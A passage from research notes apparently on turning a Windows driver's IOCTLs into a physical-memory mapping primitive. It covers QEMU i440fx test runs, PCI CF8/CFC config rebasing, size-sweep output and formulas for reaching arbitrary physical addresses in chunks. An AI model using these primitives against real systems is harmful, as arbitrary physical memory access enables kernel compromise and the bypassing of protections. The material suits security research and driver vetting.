So **CFC-only writes immediately after `0x244C` sel 0 did NOT rebase cfg48 on our i440fx run**; QEMU's `pci_host_config_write` ignores non-4-byte writes to 0xCF8 (confirmed in QEMU source: `if (addr != 0 || len != 4) return;`), and Windows HAL's `HalGetBusDataByOffset` did not leave `config_reg=0x80000048` at that point in our run (or restored it). dynamic-qemu-runner's live result that CFC byte writes changed cfg48 likely used their PortHelper to set CONFIG_ADDRESS with a dword OUT first. Therefore Route A (pure driver 0x2488-only CF8/CFC rebase) is **not proven on QEMU i440fx**; it may work on real silicon whose CF8 register accepts byte writes or whose HAL leaves the latch, but the robust route is ECAM (Route B) or a platform where byte CF8 writes are accepted. All other 0x2450 reads in prtest3 still confirmed the window/offset arithmetic with base=0 (output bytes at offset 0x26E8 came from physical 0x5948+0x26E8=0x8030, matching neither helper target at 0x12800000/0xF0000).

The 0x2488 CFC byte write itself is proven (dynamic-qemu-runner VGA BAR/cfg48 change with CF8 set); the missing piece for pure-driver QEMU proof is only setting CONFIG_ADDRESS, which 0x2488 can only do byte-wise and QEMU ignores.


## 9.2 prtest4 length sweep — extracted `qemu_i440fx_prtest4.txt`

Live WinPE 19041.1/i440fx/2GB, cfg48=0 (base 0, sel0 PA=0x5948, sel2 PA=0x5918). `0x2450` sel0 sweep:

```text
size     0x1000 ok ret=0x1000     size 0x1001 ok ret=0x1001
size     0x2000..0x10000 all ok (ret=size)
size    0x20000 ok ret=0x20000
size    0x40000 ok ret=0x40000
size    0x80000 ok ret=0x80000
size   0x100000 ok ret=0x100000
size   0x180000 ok ret=0x180000
size   0x200000 fail err=31 (0xC0000001)
size   0x400000 fail err=31
size   0x800000 fail err=31
size  0x1000000 fail err=31
```

`0x2460` selector `0xFED00000` sweep:

```text
size 0x1000..0x180000 all ok; 0x200000 ok; 0x400000 ok; 0x800000 ok; 0x1000000 ok (ret=0x1000000, first=01a28680)
```

Interpretation:
- **No alignment requirement:** 0x1001 and 0x2000 etc at unaligned PA 0x5948 all succeed; `MmMapIoSpaceEx` handles `PA&0xFFF` via page offset and maps extra page.
- **No hard 4KB cap:** at least 0x180000 (1.5 MiB) succeeded in our run; pci-dma's 1MB/64KB failures in their q35 run are due to slow-path `MiReserveSystemPtes` contiguous-PTE allocation/hole variability (258/257 pages for 1MB; 513 pages at 0x200000 in our run). Our 0x2460 succeeded even at 16MB, showing the other path works for large MMIO ranges; reliability is best <=64KB (<=0x40 pages fast path).
- **Practical chunk rule:** use `size <= 0x10000` (64KB) per call, or exact fast-path `size <= 0x40000 - (PA & 0xFFF)`. With a programmable 32KB-aligned MCHBAR base, use selector 2 (`const=0x5918`), `base=(PA-0x5918)&~0x7FFF`, `off=PA-(base+0x5918) <= 0x7FFF`, `size=off+len <= ~0x8000+len` — always well inside the fast path; every PA>=0x5918 reachable, no 16% residue limit.
- **0x2454 same MmMapIoSpace limits** (plus selector fallthrough bug); 0x201C/0x2018 cached maps fixed 0xC00 (<64KB) so unaffected by PTE size limits.
